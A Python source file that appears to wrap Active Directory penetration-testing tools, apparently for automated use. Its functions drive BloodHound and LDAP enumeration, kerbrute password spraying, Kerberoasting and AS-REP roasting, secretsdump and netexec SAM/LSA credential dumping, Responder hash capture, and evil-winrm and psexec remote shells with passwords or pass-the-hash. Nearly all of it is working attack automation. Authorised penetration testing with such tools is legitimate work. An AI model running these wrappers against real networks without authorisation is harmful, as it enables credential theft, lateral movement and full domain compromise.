"""Active Directory penetration testing tool wrappers."""

from tools.executor import run, run_shell


def bloodhound_collect(domain: str, username: str, password: str, dc_ip: str, collection: str = "All") -> dict:
    return run(
        "bloodhound-python",
        ["-d", domain, "-u", username, "-p", password, "-c", collection, "--dc", dc_ip, "-ns", dc_ip, "--zip"],
        timeout=300,
    )


def ldap_dump(dc_ip: str, domain: str, username: str, password: str, output_dir: str = "/tmp/ldap_dump") -> dict:
    return run(
        "ldapdomaindump",
        [f"ldap://{dc_ip}", "-u", f"{domain}\\{username}", "-p", password, "-o", output_dir],
        timeout=120,
    )


def kerbrute_userenum(dc_ip: str, domain: str, userlist: str) -> dict:
    return run("kerbrute", ["userenum", "--dc", dc_ip, "-d", domain, userlist], timeout=120)


def kerbrute_spray(dc_ip: str, domain: str, userlist: str, password: str) -> dict:
    return run("kerbrute", ["passwordspray", "--dc", dc_ip, "-d", domain, userlist, password], timeout=120)


def kerberoast(dc_ip: str, domain: str, username: str, password: str) -> dict:
    return run(
        "impacket-GetUserSPNs",
        [f"{domain}/{username}:{password}", "-dc-ip", dc_ip, "-request"],
        timeout=60,
    )


def asreproast(dc_ip: str, domain: str, users_file: str = "") -> dict:
    args = [f"{domain}/", "-dc-ip", dc_ip, "-request"]
    if users_file:
        args += ["-usersfile", users_file]
    return run("impacket-GetNPUsers", args, timeout=60)


def secretsdump(target: str, domain: str, username: str, password: str = "", hash_val: str = "") -> dict:
    if hash_val:
        creds = f"{domain}/{username}@{target}"
        args = [creds, "-hashes", f":{hash_val}"]
    else:
        args = [f"{domain}/{username}:{password}@{target}"]
    return run("impacket-secretsdump", args, timeout=120)


def crackmapexec_smb(
    target: str,
    username: str = "",
    password: str = "",
    domain: str = "",
    action: str = "",
) -> dict:
    base = [target]
    if username:
        base += ["-u", username, "-p", password]
    if domain:
        base += ["-d", domain]

    action_flags = {
        "shares": ["--shares"],
        "users": ["--users"],
        "groups": ["--groups"],
        "pass_pol": ["--pass-pol"],
        "sam": ["--sam"],
        "lsa": ["--lsa"],
        "sessions": ["--sessions"],
    }
    extra = action_flags.get(action, [])

    result = run("netexec", ["smb"] + base + extra, timeout=60)
    if not result["success"] and "not found" in result.get("stderr", ""):
        result = run("crackmapexec", ["smb"] + base + extra, timeout=60)
    return result


def responder_capture(interface: str, duration: int = 60) -> dict:
    return run_shell(f"timeout {duration} responder -I {interface} -wd 2>&1", timeout=duration + 5)


def evil_winrm(target: str, username: str, password: str = "", hash_val: str = "") -> dict:
    args = ["-i", target, "-u", username]
    if password:
        args += ["-p", password]
    elif hash_val:
        args += ["-H", hash_val]
    return run("evil-winrm", args, timeout=30)


def psexec(target: str, domain: str, username: str, password: str = "", hash_val: str = "") -> dict:
    if hash_val:
        args = [f"{domain}/{username}@{target}", "-hashes", f":{hash_val}"]
    else:
        args = [f"{domain}/{username}:{password}@{target}"]
    return run("impacket-psexec", args, timeout=30)


def enum_domain(dc_ip: str, domain: str, username: str = "", password: str = "") -> dict:
    args = ["-A", dc_ip]
    if username:
        args += ["-u", username, "-p", password]
    return run("enum4linux-ng", args, timeout=120)
